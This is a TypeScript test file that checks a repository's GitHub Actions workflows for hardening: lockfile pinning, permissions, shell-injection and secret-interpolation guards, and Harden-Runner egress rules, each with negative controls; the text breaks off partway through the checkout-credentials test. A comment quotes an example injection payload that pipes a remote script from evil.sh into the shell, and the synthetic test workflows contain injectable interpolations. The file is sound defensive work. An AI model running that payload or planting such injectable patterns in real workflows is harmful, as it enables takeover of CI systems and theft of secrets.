import { existsSync, readFileSync } from 'node:fs'
import { readdir } from 'node:fs/promises'
import { join } from 'node:path'
import { describe, expect, it } from 'vitest'
import {
  isMap,
  isPair,
  isScalar,
  isSeq,
  LineCounter,
  type Node,
  parseDocument,
  type Scalar,
  type YAMLMap,
} from 'yaml'
import { jobBlocks, jobNeeds } from '../../../scripts/check-required-checks.mjs'

/**
 * Guard the CI/CD workflows against silently losing the hardening added 2026-08-12.
 *
 * WHY A TEST AND NOT A REVIEW. Every property below is invisible in the thing it
 * protects: a workflow with a mutable action tag, an over-permissioned token or an
 * interpolated shell string runs exactly as green as a hardened one. There is no
 * failing output to notice. The only moment the difference shows is the moment it
 * is being exploited, and by then the evidence is in someone else's logs.
 *
 * This repository has already been bitten by the general shape twice, both recorded
 * in CLAUDE.md: the alerting branch of uptime.yml was silently disabled for 17 days
 * because nothing exercised the path that only runs when things are broken, and
 * gitleaks lived in its own workflow where `needs:` could not reach it, so a commit
 * carrying a live key was scanned, flagged red, and deployed anyway. Both were
 * "obviously fine" until measured.
 *
 * WHY IT LIVES IN apps/cms. Same reasoning as claudeMd.test.ts and
 * mediaReferences.test.ts: this is a repo-wide check belonging to no app, and
 * apps/cms is the workspace that both runs vitest and carries node types.
 * `packages/shared` deliberately has neither, so node globals cannot leak into code
 * the Workers import.
 *
 * YAML AST PARSING. `apps/cms` declares `yaml` as a direct `devDependency` so the
 * security-critical guards below (lockfile/docker pinning, shell injection, secret
 * interpolation, `pull_request_target` triggers, checkout `persist-credentials`, and
 * binary download checksums) parse workflows and `.github/workflows/actions.lock`
 * structurally with `LineCounter` for exact `file:line` reporting, without brittle
 * indentation heuristics. `packages/shared` stays free of Node and YAML dependencies.
 */

const REPO_ROOT = join(import.meta.dirname, '..', '..', '..')
const WORKFLOW_DIR = join(REPO_ROOT, '.github', 'workflows')

async function workflowFiles(): Promise<string[]> {
  const names = await readdir(WORKFLOW_DIR)
  return names.filter((n) => n.endsWith('.yml') || n.endsWith('.yaml')).sort()
}

function read(name: string): string {
  return readFileSync(join(WORKFLOW_DIR, name), 'utf8')
}

/**
 * Jobs declared in ci.yml, and the job list in `deploy.needs`.
 *
 * Pure functions on a source string, like jobsWithoutTimeout above, so the negative
 * control can run them against a synthetic workflow instead of against the repo.
 */
function declaredJobs(source: string): string[] {
  const lines = source.split('\n')
  const jobsAt = lines.findIndex((l) => /^jobs:\s*$/.test(l))
  if (jobsAt === -1) return []
  const out: string[] = []
  for (const line of lines.slice(jobsAt + 1)) {
    if (/^\S/.test(line)) break
    const match = /^ {2}([A-Za-z0-9_-]+):\s*$/.exec(line)
    if (match?.[1]) out.push(match[1])
  }
  return out
}

/**
 * Every job a DEPLOY job waits for, DIRECTLY OR THROUGH ANOTHER JOB. The deploy jobs are
 * `deploy` (the site) and, since 2026-09-29, `deploy-shrink` (moved in from
 * deploy-shrink.yml); `changes` and `shrink-image-audit` gate only the latter.
 *
 * Since 2026-09-29 the browser tests run as `e2e-shard` (a matrix) behind a small `e2e`
 * job that deploy.needs names; `e2e-shard` gates the deploy through `e2e`, and a rule
 * that only read deploy.needs itself would call it ungated. Walks `needs:` with the
 * parser scripts/check-required-checks.mjs already uses, scoped to each job — the copy
 * this replaced read the FIRST `needs: [` anywhere in the file, so `e2e`'s own list,
 * which sits above `deploy`, would have been taken for the deploy's.
 */
function gatingJobs(source: string): Set<string> {
  const jobs = jobBlocks(source)
  const seen = new Set<string>()
  const queue = [
    ...jobNeeds(jobs.get('deploy') ?? ''),
    ...jobNeeds(jobs.get('deploy-shrink') ?? ''),
  ]
  while (queue.length > 0) {
    const id = queue.shift()!
    if (seen.has(id)) continue
    seen.add(id)
    queue.push(...jobNeeds(jobs.get(id) ?? ''))
  }
  return seen
}

/**
 * Versions in a `container:` `image: .../playwright:vX.Y.Z-suffix` line.
 *
 * Kept as a pure function on a source string, like jobsWithoutTimeout above, so the
 * negative control can prove it distinguishes a match from a mismatch instead of
 * returning [] for everything.
 */
/**
 * Every declared Playwright image version, from a workflow `container.image:` OR a
 * Dockerfile `FROM`.
 *
 * ⚠️ THE `FROM` HALF WAS ADDED 2026-09-08 IN THE SAME CHANGE THAT MOVED THE PIN, and
 * skipping it would have made this whole rule inert. `ci.yml`'s two container jobs were
 * replaced by a self-hosted runner built FROM the same image
 * regex that only reads `image:` then finds nothing, the loop below never executes, and
 * the assertion passes for a repo whose runner image could drift freely. That is this
 * repo's most repeated CI failure (a gate that stops gating: 2026-08-15, 2026-08-17,
 * and `scripts/live-products.mjs` twice), reproduced by deleting a container.
 *
 * The caller therefore also asserts the count is non-zero — finding NOTHING is now a
 * failure, not a pass.
 */
function playwrightImageVersions(source: string): string[] {
  return [...source.matchAll(/(?:image:|FROM)\s*\S*playwright:v(\d+\.\d+\.\d+)\b/g)]
    .map((m) => m[1])
    .filter((v): v is string => v !== undefined)
}

/**
 * Playwright image references (a workflow `image:` or a Dockerfile `FROM`) that carry no
 * `@sha256:` digest. Pure, so the negative control can prove it fires.
 */
function playwrightImagesWithoutDigest(source: string): string[] {
  return [...source.matchAll(/(?:image:|FROM)\s*(\S*playwright:v\d+\.\d+\.\d+\S*)/g)]
    .map((m) => m[1] ?? '')
    .filter((ref) => !/@sha256:[0-9a-f]{64}$/.test(ref))
}

/**
 * Job keys (two-space indent under `jobs:`) that declare no `timeout-minutes`.
 *
 * Exported shape kept simple — takes a source string, returns job names — so the
 * negative controls below can run it against a synthetic workflow rather than
 * against the repo, which is the only way to prove it can fail.
 */
function jobsWithoutTimeout(source: string): string[] {
  const lines = source.split('\n')
  const jobsAt = lines.findIndex((l) => /^jobs:\s*$/.test(l))
  if (jobsAt === -1) return []

  const offenders: string[] = []
  let current: string | null = null
  let hasTimeout = false

  const close = () => {
    if (current && !hasTimeout) offenders.push(current)
  }

  for (let i = jobsAt + 1; i < lines.length; i++) {
    const line = lines[i]!
    const header = line.match(/^ {2}([A-Za-z_][\w-]*):\s*$/)
    if (header) {
      close()
      current = header[1]!
      hasTimeout = false
      continue
    }
    // A non-indented line ends the jobs block entirely.
    if (line.trim() !== '' && !/^\s/.test(line)) break
    if (current && /^ {4}timeout-minutes:\s*\d+/.test(line)) hasTimeout = true
  }
  close()
  return offenders
}

/**
 * Lines belonging to a `run:` block — i.e. shell. Everything else in a workflow is
 * expression context, where `${{ }}` is evaluated by Actions rather than pasted into
 * a shell, and is therefore not an injection site.
 *
 * A `run:` block is the run line itself plus every following line indented deeper
 * than the key. Blank lines do not end it; a line at or below the key's indent does.
 */
function shellLines(source: string): { line: string; number: number }[] {
  const lines = source.split('\n')
  const out: { line: string; number: number }[] = []
  let blockIndent: number | null = null

  for (let i = 0; i < lines.length; i++) {
    const line = lines[i]!
    const runMatch = line.match(/^(\s*)(?:- )?run:/)

    if (runMatch) {
      blockIndent = runMatch[1]!.length
      out.push({ line, number: i + 1 })
      continue
    }
    if (blockIndent === null) continue
    if (line.trim() === '') continue

    const indent = line.length - line.trimStart().length
    if (indent > blockIndent) {
      out.push({ line, number: i + 1 })
    } else {
      blockIndent = null
    }
  }
  return out
}

/**
 * 1-based line numbers of `runs-on:` values naming a moving `*-latest` image.
 *
 * Pure, like jobsWithoutTimeout, so the negative control can prove it fires on a
 * synthetic workflow. Comment lines are skipped: a note may mention the old label.
 */
function floatingRunnerLabels(source: string): number[] {
  const out: number[] = []
  source.split('\n').forEach((line, i) => {
    if (/^\s*#/.test(line)) return
    if (/^\s*runs-on:.*\b(?:ubuntu|macos|windows)-latest\b/.test(line)) out.push(i + 1)
  })
  return out
}

/**
 * Jobs whose FIRST step is not the StepSecurity Harden-Runner network guard, skipping
 * `container:` jobs (it needs sudo on the VM, so it cannot run inside one — its own
 * docs/limitations.md). Pure, so the negative control can run it on a synthetic workflow.
 */
function jobsWithoutNetworkGuard(source: string): string[] {
  const offenders: string[] = []
  for (const [id, text] of jobBlocks(source)) {
    if (/^ {4}container:/m.test(text)) continue
    const afterSteps = text.split(/^ {4}steps:\s*$/m)[1]
    if (afterSteps === undefined) continue // a reusable-workflow call has no steps
    const firstStep = afterSteps.split(/^ {6}- /m)[1] ?? ''
    if (!/^(?:name:[^\n]*\n\s+)?uses:\s*step-security\/harden-runner@/m.test(firstStep)) {
      offenders.push(id)
    }
  }
  return offenders
}

/** True when a job block declares `environment: production` at job level (all three YAML forms). */
function isProductionJob(jobText: string): boolean {
  let inEnv = false
  for (const line of jobText.split('\n')) {
    if (line.trim() === '' || /^\s*#/.test(line)) continue
    if (inEnv) {
      if (/^ {4}\S/.test(line)) {
        inEnv = false
      } else {
        const nameMatch = /^ {6}name:\s*['"]?([^'"#\s]+)['"]?/.exec(line)
        if (nameMatch?.[1] === 'production') return true
        continue
      }
    }
    const envMatch = /^ {4}environment:(?:\s+(.*?))?\s*$/.exec(line)
    if (!envMatch) continue
    const value = (envMatch[1] ?? '').replace(/\s+#.*$/, '').trim()
    if (/^['"]?production['"]?$/.test(value)) return true
    if (/^\{.*\bname\s*:\s*['"]?production['"]?\s*[,}]/.test(value)) return true
    if (value === '') inEnv = true
  }
  return false
}

/**
 * True when a job block grants `contents: write`, `attestations: write`, or `id-token: write`
 * at job level (block mapping, inline flow mapping, or `write-all`).
 */
function hasPrivilegedWritePermission(jobText: string): boolean {
  let inPermissions = false
  for (const line of jobText.split('\n')) {
    if (line.trim() === '' || /^\s*#/.test(line)) continue
    if (inPermissions) {
      if (/^ {4}\S/.test(line)) {
        inPermissions = false
      } else {
        if (/^ {6}(?:contents|attestations|id-token):\s*['"]?write['"]?(?:\s+#.*)?$/.test(line)) {
          return true
        }
        continue
      }
    }
    const permMatch = /^ {4}permissions:(?:\s+(.*?))?\s*$/.exec(line)
    if (!permMatch) continue
    const value = (permMatch[1] ?? '').replace(/\s+#.*$/, '').trim()
    if (/^['"]?write-all['"]?$/.test(value)) return true
    if (/^\{.*\b(?:contents|attestations|id-token)\s*:\s*['"]?write['"]?\b.*\}$/.test(value)) {
      return true
    }
    if (value === '') inPermissions = true
  }
  return false
}

/**
 * Non-container jobs declaring `environment: production` or granting privileged write permissions
 * (`contents: write`, `attestations: write`, or `id-token: write`) whose Harden-Runner step does
 * not set `egress-policy: block` with at least one host:port in `allowed-endpoints` (using `>-`
 * when folded so no trailing newline turns the last port into 0). Pure, so the negative control
 * can run it on a synthetic workflow.
 */
function productionJobsWithoutBlockMode(
  source: string,
  excludedJobs?: ReadonlySet<string>,
): { checked: number; offenders: string[] } {
  const offenders: string[] = []
  let checked = 0

  for (const [id, text] of jobBlocks(source)) {
    if (/^ {4}container:/m.test(text)) continue
    if (excludedJobs?.has(id)) continue
    if (!isProductionJob(text) && !hasPrivilegedWritePermission(text)) continue
    const afterSteps = text.split(/^ {4}steps:\s*$/m)[1]
    if (afterSteps === undefined) continue // a reusable-workflow call has no steps
    checked++

    const firstStep = (afterSteps.split(/^ {6}- /m)[1] ?? '')
      .split('\n')
      .filter((line) => !/^\s*#/.test(line))
      .join('\n')

    if (!/^(?:name:[^\n]*\n\s+)?uses:\s*step-security\/harden-runner@/m.test(firstStep)) {
      offenders.push(`${id}: first step is not step-security/harden-runner`)
      continue
    }

    if (!/^\s+egress-policy:\s*['"]?block['"]?\s*(?:#.*)?$/m.test(firstStep)) {
      offenders.push(`${id}: egress-policy is not block`)
      continue
    }

    const stepLines = firstStep.split('\n')
    const epIndex = stepLines.findIndex((line) => /^\s+allowed-endpoints:/.test(line))
    if (epIndex === -1) {
      offenders.push(`${id}: missing allowed-endpoints`)
      continue
    }

    const epLine = stepLines[epIndex]!
    const epIndent = epLine.search(/\S/)
    const epValue = epLine
      .replace(/^\s+allowed-endpoints:\s*/, '')
      .replace(/\s+#.*$/, '')
      .trim()

    let endpointText = ''
    if (/^[|>]/.test(epValue)) {
      if (epValue !== '>-') {
        offenders.push(`${id}: allowed-endpoints must use >- (found ${epValue})`)
        continue
      }
      const collected: string[] = []
      for (const next of stepLines.slice(epIndex + 1)) {
        if (next.trim() === '') continue
        if (next.search(/\S/) <= epIndent) break
        collected.push(next.trim())
      }
      endpointText = collected.join(' ')
    } else {
      endpointText = epValue.replace(/^['"]|['"]$/g, '')
    }

    if (!/[a-z0-9*.-]+:\d+/i.test(endpointText)) {
      offenders.push(`${id}: allowed-endpoints has no host:port entries`)
    }
  }

  return { checked, offenders }
}

function parseWorkflowDoc(source: string) {
  const lineCounter = new LineCounter()
  const doc = parseDocument(source, { lineCounter })
  return { doc, lineCounter }
}

function lineOf(node: Node | null | undefined, lineCounter: LineCounter): number {
  if (!node?.range) return 1
  return lineCounter.linePos(node.range[0]).line
}

type ParsedStep = {
  job: string
  stepNode: YAMLMap
  stepLine: number
  lineCounter: LineCounter
  source: string
}

/**
 * Iterate every step map in a workflow (under `jobs.<id>.steps`) or a top-level
 * sequence of steps (used by compact synthetic unit-test snippets).
 */
function iterWorkflowSteps(source: string): ParsedStep[] {
  const { doc, lineCounter } = parseWorkflowDoc(source)
  const out: ParsedStep[] = []
  const root = doc.contents

  if (isSeq(root)) {
    for (const item of root.items) {
      if (isMap(item)) {
        out.push({
          job: '<top>',
          stepNode: item,
          stepLine: lineOf(item, lineCounter),
          lineCounter,
          source,
        })
      }
    }
    return out
  }

  if (!isMap(root)) return out
  const jobsNode = root.get('jobs', true)
  if (!isMap(jobsNode)) return out

  for (const jobPair of jobsNode.items) {
    if (!isPair(jobPair) || !isScalar(jobPair.key) || !isMap(jobPair.value)) continue
    const job = String(jobPair.key.value)
    const stepsNode = jobPair.value.get('steps', true)
    if (!isSeq(stepsNode)) continue
    for (const item of stepsNode.items) {
      if (isMap(item)) {
        out.push({ job, stepNode: item, stepLine: lineOf(item, lineCounter), lineCounter, source })
      }
    }
  }
  return out
}

type UsesEntry = {
  ref: string
  line: number
  comment: string
}

/** Every `uses:` scalar in a workflow (both job-level reusable workflows and step-level actions). */
function iterUsesEntries(source: string): UsesEntry[] {
  const { doc, lineCounter } = parseWorkflowDoc(source)
  const out: UsesEntry[] = []
  const root = doc.contents

  const pushUses = (map: YAMLMap) => {
    const usesNode = map.get('uses', true)
    if (isScalar(usesNode) && typeof usesNode.value === 'string') {
      out.push({
        ref: usesNode.value.trim(),
        line: lineOf(usesNode, lineCounter),
        comment: usesNode.comment ?? '',
      })
    }
  }

  if (isSeq(root)) {
    for (const item of root.items) {
      if (isMap(item)) pushUses(item)
    }
    return out
  }

  if (!isMap(root)) return out
  const jobsNode = root.get('jobs', true)
  if (!isMap(jobsNode)) return out

  for (const jobPair of jobsNode.items) {
    if (!isPair(jobPair) || !isMap(jobPair.value)) continue
    pushUses(jobPair.value)
    const stepsNode = jobPair.value.get('steps', true)
    if (!isSeq(stepsNode)) continue
    for (const item of stepsNode.items) {
      if (isMap(item)) pushUses(item)
    }
  }
  return out
}

/**
 * Extract every line of a parsed `run:` scalar along with its 1-based source line number.
 * Includes `#` comment lines — GitHub Actions interpolates `${{ ... }}` before bash runs.
 */
function runScalarLines(
  runNode: Scalar,
  lineCounter: LineCounter,
  source: string,
): { line: string; number: number }[] {
  if (typeof runNode.value !== 'string') return []
  const startLine = lineOf(runNode, lineCounter)
  const value = runNode.value

  if (runNode.type === 'BLOCK_LITERAL') {
    const trimmedTrailing = value.endsWith('\n') ? value.slice(0, -1) : value
    if (trimmedTrailing === '') return []
    return trimmedTrailing.split('\n').map((line, idx) => ({ line, number: startLine + 1 + idx }))
  }

  if (runNode.type === 'BLOCK_FOLDED' && runNode.range) {
    const raw = source.slice(runNode.range[0], runNode.range[1])
    const nl = raw.indexOf('\n')
    const rawLines =
      nl === -1
        ? []
        : raw
            .slice(nl + 1)
            .replace(/\n$/, '')
            .split('\n')
    const entries = rawLines.map((line, idx) => ({ line, number: startLine + 1 + idx }))
    // Also include the folded value at startLine in case an expression spans folded lines.
    if (value.trim() !== '') entries.push({ line: value.trim(), number: startLine })
    return entries
  }

  // Plain, single-quoted, or double-quoted scalar.
  const lines = value.split('\n')
  return lines.map((line, idx) => ({ line, number: startLine + idx }))
}

/** The lockfile's two sections: which refs each workflow uses, and the commit each ref locks. */
function parseLockfile(text: string): {
  workflows: Map<string, Set<string>>
  commits: Map<string, string>
} {
  const workflows = new Map<string, Set<string>>()
  const commits = new Map<string, string>()
  const doc = parseDocument(text)
  const root = doc.contents
  if (!isMap(root)) return { workflows, commits }

  const workflowsNode = root.get('workflows', true)
  if (isMap(workflowsNode)) {
    for (const pair of workflowsNode.items) {
      if (!isPair(pair) || !isScalar(pair.key) || typeof pair.key.value !== 'string') continue
      const name = pair.key.value.replace(/^\.github\/workflows\//, '')
      const refs = new Set<string>()
      if (isSeq(pair.value)) {
        for (const item of pair.value.items) {
          if (isScalar(item) && typeof item.value === 'string') refs.add(item.value)
        }
      }
      workflows.set(name, refs)
    }
  }

  const depsNode = root.get('dependencies', true)
  if (isMap(depsNode)) {
    for (const pair of depsNode.items) {
      if (!isPair(pair) || !isScalar(pair.key) || typeof pair.key.value !== 'string') continue
      if (!isMap(pair.value)) continue
      const commitVal = pair.value.get('commit')
      if (typeof commitVal === 'string') {
        const match = /^sha1-([0-9a-f]{40})$/.exec(commitVal)
        if (match?.[1]) commits.set(pair.key.value, match[1])
      }
    }
  }

  return { workflows, commits }
}

/** Every `uses:` in one workflow that is neither lockfile-covered nor a commented SHA nor a digest-pinned docker ref. */
function pinOffenders(
  file: string,
  source: string,
  lock: ReturnType<typeof parseLockfile>,
): string[] {
  const offenders: string[] = []
  const name = file.replace(/^.*\//, '')
  for (const { ref, line, comment } of iterUsesEntries(source)) {
    if (ref.startsWith('./')) continue
    const where = `${file}:${line}`
    if (ref.startsWith('docker://')) {
      if (!/@sha256:[0-9a-f]{64}$/.test(ref)) {
        offenders.push(
          `${where} docker:// ref must be pinned to a 64-hex @sha256: digest -> ${ref}`,
        )
      }
      continue
    }
    if (/@[0-9a-f]{40}$/.test(ref)) {
      if (!/\bv\d+\.\d+\.\d+\b/.test(comment))
        offenders.push(`${where} SHA-pinned but no "# vX.Y.Z" comment -> ${ref}`)
      continue
    }
    const [action, tag] = ref.split('@')
    if (!tag || !/^v\d+\.\d+\.\d+$/.test(tag)) {
      offenders.push(`${where} needs a full version tag (vX.Y.Z) or a SHA -> ${ref}`)
      continue
    }
    const repoRef = `${action!.split('/').slice(0, 2).join('/')}@${tag}`
    const workflowRefs = lock.workflows.get(name)
    if (!workflowRefs) offenders.push(`${where} workflow not onboarded to actions.lock -> ${ref}`)
    else if (!lock.commits.has(repoRef))
      offenders.push(`${where} ${repoRef} not in actions.lock — run gh actions-lock`)
    else if (!workflowRefs.has(repoRef))
      offenders.push(
        `${where} ${repoRef} not listed for ${name} in actions.lock — run gh actions-lock`,
      )
  }
  return offenders
}

/** Untrusted expression interpolations inside any parsed `run:` scalar (including `#` comment lines). */
function shellInjectionOffenders(file: string, source: string): string[] {
  const offenders: string[] = []
  const dangerous = /\$\{\{[^}]*\b(?:github\.(?:event\.|head_ref\b|ref_name\b)|inputs\.)/
  const seen = new Set<string>()

  for (const { stepNode, lineCounter } of iterWorkflowSteps(source)) {
    const runNode = stepNode.get('run', true)
    if (!isScalar(runNode)) continue
    for (const { line, number } of runScalarLines(runNode, lineCounter, source)) {
      if (dangerous.test(line)) {
        const entry = `${file}:${number} -> ${line.trim()}`
        if (!seen.has(entry)) {
          seen.add(entry)
          offenders.push(entry)
        }
      }
    }
  }
  return offenders
}

/** Every `actions/checkout@*` step that does not set `with['persist-credentials'] === false`. */
function checkoutOffenders(file: string, source: string): string[] {
  const offenders: string[] = []

  for (const { stepNode, lineCounter } of iterWorkflowSteps(source)) {
    const usesNode = stepNode.get('uses', true)
    if (!isScalar(usesNode) || typeof usesNode.value !== 'string') continue
    if (!usesNode.value.trim().startsWith('actions/checkout@')) continue

    const withNode = stepNode.get('with', true)
    const persistCredentials = isMap(withNode) ? withNode.get('persist-credentials') : undefined
    if (persistCredentials !== false) {
      offenders.push(
        `${file}:${lineOf(usesNode, lineCounter)} checkout without persist-credentials: false`,
      )
    }
  }
  return offenders
}

/**
 * Secret context interpolations inside any parsed `run:` scalar (including `#` comment lines).
 * Matches dot notation (`secrets.TOKEN`), bracket notation (`secrets['TOKEN']` / `secrets["TOKEN"]`),
 * and compound expressions (`format('{0}', secrets.TOKEN)`, `toJSON(secrets)`), while ignoring
 * `secrets` as a property on another context (e.g. `needs.secrets.result`).
 */
function secretInterpolationOffenders(file: string, source: string): string[] {
  const offenders: string[] = []
  const seen = new Set<string>()
  const secretContextRef = /(?<!\.\s*)(?<![\w-])secrets(?![\w-])/i

  const referencesSecrets = (line: string): boolean => {
    for (const expr of line.matchAll(/\$\{\{([\s\S]*?)\}\}/g)) {
      // Strip single-quoted GitHub Actions string literals so `'no secrets'` is ignored
      // while `secrets['TOKEN']` becomes `secrets['']` and still matches.
      const stripped = (expr[1] ?? '').replace(/'(?:''|[^'])*'/g, "''")
      if (secretContextRef.test(stripped)) return true
    }
    return false
  }

  for (const { stepNode, lineCounter } of iterWorkflowSteps(source)) {
    const runNode = stepNode.get('run', true)
    if (!isScalar(runNode)) continue
    for (const { line, number } of runScalarLines(runNode, lineCounter, source)) {
      if (referencesSecrets(line)) {
        const entry = `${file}:${number} -> ${line.trim()}`
        if (!seen.has(entry)) {
          seen.add(entry)
          offenders.push(entry)
        }
      }
    }
  }
  return offenders
}

/**
 * Top-level `on:` triggers that use `pull_request_target` in scalar, sequence, or mapping YAML form.
 */
function pullRequestTargetOffenders(file: string, source: string): string[] {
  const { doc, lineCounter } = parseWorkflowDoc(source)
  const root = doc.contents
  if (!isMap(root)) return []

  const onNode: unknown = root.get('on', true)
  const offenders: string[] = []

  if (isScalar(onNode)) {
    if (typeof onNode.value === 'string' && onNode.value.trim() === 'pull_request_target') {
      offenders.push(`${file}:${lineOf(onNode, lineCounter)}`)
    }
    return offenders
  }

  if (isSeq(onNode)) {
    for (const item of onNode.items) {
      if (
        isScalar(item) &&
        typeof item.value === 'string' &&
        item.value.trim() === 'pull_request_target'
      ) {
        offenders.push(`${file}:${lineOf(item, lineCounter)}`)
      }
    }
    return offenders
  }

  if (isMap(onNode)) {
    for (const pair of onNode.items) {
      if (
        isPair(pair) &&
        isScalar(pair.key) &&
        typeof pair.key.value === 'string' &&
        pair.key.value.trim() === 'pull_request_target'
      ) {
        offenders.push(`${file}:${lineOf(pair.key, lineCounter)}`)
      }
    }
  }

  return offenders
}

describe('workflow hardening', () => {
  it('has workflows to check (the guard must not pass by finding nothing)', async () => {
    const files = await workflowFiles()
    expect(files.length).toBeGreaterThanOrEqual(6)
  })

  /**
   * A mutable tag (`@v7`) is a promise by the action's owner that they will not push
   * anything hostile to it. That promise held for `tj-actions/changed-files` right up
   * until March 2025, when a compromised token retagged every version to a payload
   * that dumped runner memory — including secrets — into build logs, across tens of
   * thousands of repositories at once.
   *
   * SINCE 2026-11-07 (owner decision) EVERY WORKFLOW RUNS FROM THE LOCKFILE,
   * `.github/workflows/actions.lock` (GitHub: "the strongest protection available, and
   * supersedes SHA pinning", Secure use reference, read that day). A workflow names a FULL
   * version tag (`@v7.0.1`, never `@v7`), and the lockfile records the exact commit and the
   * source repository's ids; GitHub runs that commit and refuses the run if they disagree.
   * `gh actions-lock` now writes tags, so a SHA pin with a `# vX.Y.Z` comment is still
   * accepted for an action it could not lock. Scorecard's Pinned-Dependencies does not read
   * the lockfile and measured 2 (9 with SHAs); the owner accepted that.
   */
  it('runs every action from the lockfile (a full version tag it records), or a commented SHA', async () => {
    const lock = parseLockfile(read('actions.lock'))
    const offenders: string[] = []
    for (const file of await workflowFiles()) {
      offenders.push(...pinOffenders(file, read(file), lock))
    }
    expect(offenders, offenders.join('\n')).toEqual([])
  })

  it('negative control: a moving tag, an unlocked tag, a missing per-workflow entry, an unlocked workflow, and an unpinned docker:// ref are each caught', () => {
    const lock = parseLockfile(`version: 'v0.0.3'
workflows:
    '.github/workflows/a.yml':
        - 'actions/checkout@v7.0.1'
    '.github/workflows/other.yml':
        - 'actions/checkout@v7.0.1'
        - 'pnpm/action-setup@v6.1.1'
dependencies:
    'actions/checkout@v7.0.1':
        ref: 'v7.0.1'
        commit: 'sha1-3d3c42e5aac5ba805825da76410c181273ba90b1'
    'pnpm/action-setup@v6.1.1':
        ref: 'v6.1.1'
        commit: 'sha1-aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa'
`)
    const VALID_DIGEST = 'a'.repeat(64)
    expect(pinOffenders('a.yml', '      - uses: actions/checkout@v7.0.1\n', lock)).toEqual([])
    expect(pinOffenders('a.yml', '      - uses: ./local-action\n', lock)).toEqual([])
    expect(
      pinOffenders('a.yml', `      - uses: docker://alpine:3.20@sha256:${VALID_DIGEST}\n`, lock),
    ).toEqual([])
    expect(pinOffenders('a.yml', '      - uses: actions/checkout@v7\n', lock)[0]).toMatch(
      /full version tag/,
    )
    expect(pinOffenders('a.yml', '      - uses: actions/setup-node@v7.1.0\n', lock)[0]).toMatch(
      /not in actions.lock/,
    )
    // Present in lock.commits (via other.yml), but absent from a.yml's own lock.workflows set.
    expect(pinOffenders('a.yml', '      - uses: pnpm/action-setup@v6.1.1\n', lock)[0]).toMatch(
      /not listed for a\.yml in actions\.lock/,
    )
    expect(pinOffenders('b.yml', '      - uses: actions/checkout@v7.0.1\n', lock)[0]).toMatch(
      /not onboarded/,
    )
    expect(pinOffenders('a.yml', '      - uses: docker://alpine:3.20\n', lock)[0]).toMatch(
      /docker:\/\/ ref must be pinned to a 64-hex @sha256: digest/,
    )
    expect(
      pinOffenders('a.yml', '      - uses: docker://alpine@sha256:deadbeef\n', lock)[0],
    ).toMatch(/docker:\/\/ ref must be pinned to a 64-hex @sha256: digest/)
    expect(
      pinOffenders(
        'b.yml',
        '      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1\n',
        lock,
      ),
    ).toEqual([])
    expect(
      pinOffenders(
        'b.yml',
        '      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1\n',
        lock,
      )[0],
    ).toMatch(/no "# vX.Y.Z" comment/)
  })

  /**
   * ⚠️ A `permissions:` block REPLACES the default grants rather than adding to them,
   * which is why this asserts PRESENCE and `contents`, not a maximal list. Getting
   * this wrong is the failure uptime.yml actually had: a block listing only
   * `issues: write` set `contents` to none, and `actions/checkout` on this private
   * repo then failed with "Repository not found" — a 404, so it read as a deleted
   * repository rather than a permissions problem, and the monitor was dead for ~23
   * hours while its failures looked like ordinary uptime alerts.
   */
  it('declares a top-level permissions block, including contents, in every workflow', async () => {
    const offenders: string[] = []

    for (const file of await workflowFiles()) {
      const source = read(file)
      // Top-level keys are at column 0.
      const hasTopLevel = /^permissions:\s*$/m.test(source)
      if (!hasTopLevel) {
        offenders.push(`${file}: no top-level "permissions:" block`)
        continue
      }
      const block = source.split(/^permissions:\s*$/m)[1] ?? ''
      const body = block.split(/\n(?=\S)/)[0] ?? ''
      if (!/^\s+contents:\s*(read|write)/m.test(body)) {
        offenders.push(
          `${file}: permissions block does not set "contents" — a block REPLACES the ` +
            `defaults, so omitting it sets contents:none and breaks actions/checkout ` +
            `with a 404 on this private repo`,
        )
      }
    }

    expect(offenders, offenders.join('\n')).toEqual([])
  })

  /**
   * `github.event.*` and `github.head_ref` are attacker-influenced strings. Inside a
   * `run:` block, `${{ }}` is textually substituted BEFORE the shell sees it, so a
   * value of `"; curl evil.sh | sh; #` executes. Passing it through `env:` and
   * referencing `"$VAR"` is inert no matter what the value contains.
   *
   * Found live in uptime.yml on 2026-08-12: `if [ "${{ github.event.inputs.target }}"
   * = "" ]` in a job holding GH_TOKEN. Only a write-access user could trigger it, so
   * it was never externally reachable — it is fixed, and pinned here, because the
   * shape is the bug and the next person to copy the block may be less lucky.
   *
   * `github.event_name` is deliberately NOT flagged: it is a fixed enum set by the
   * platform, not by any user.
   */
  it('never interpolates attacker-influenced context inside a run: block', async () => {
    const offenders: string[] = []

    for (const file of await workflowFiles()) {
      offenders.push(...shellInjectionOffenders(file, read(file)))
    }

    expect(
      offenders,
      `Interpolated untrusted context into shell. Pass it via env: and use "$VAR":\n${offenders.join('\n')}`,
    ).toEqual([])
  })

  it('negative control: shell-injection guard catches # comment interpolation, inputs.*, github.ref_name, github.head_ref, and github.event.*', () => {
    const bad = [
      'jobs:',
      '  demo:',
      '    runs-on: ubuntu-26.04',
      '    steps:',
      '      - name: comment injection',
      '        run: |',
      `          # note: \${{ github.event.pull_request.title }}`,
      `          echo "\${{ inputs.target }}"`,
      `          echo "\${{ github.ref_name }}"`,
      `          echo "\${{ github.head_ref }}"`,
    ].join('\n')

    const hits = shellInjectionOffenders('synthetic.yml', bad)
    expect(hits).toEqual([
      `synthetic.yml:7 -> # note: \${{ github.event.pull_request.title }}`,
      `synthetic.yml:8 -> echo "\${{ inputs.target }}"`,
      `synthetic.yml:9 -> echo "\${{ github.ref_name }}"`,
      `synthetic.yml:10 -> echo "\${{ github.head_ref }}"`,
    ])

    const good = [
      'jobs:',
      '  demo:',
      '    runs-on: ubuntu-26.04',
      '    steps:',
      '      - name: safe env indirection',
      '        env:',
      `          TARGET: \${{ inputs.target }}`,
      `          REF_NAME: \${{ github.ref_name }}`,
      `          PR_TITLE: \${{ github.event.pull_request.title }}`,
      '        run: |',
      `          echo "$TARGET $REF_NAME $PR_TITLE \${{ github.event_name }}"`,
    ].join('\n')

    expect(shellInjectionOffenders('synthetic.yml', good)).toEqual([])
  })

  /**
   * `actions/checkout` writes the job's token into `.git/config` by default, where
   * any code the job later runs can read it. These jobs run `pnpm install`, a build
   * and three test suites — thousands of third-party packages. No workflow here
   * pushes, so nothing needs the credential to persist.
   */
  it('sets persist-credentials: false on every checkout', async () => {
    const offenders: string[] = []

    for (const file of await workflowFiles()) {
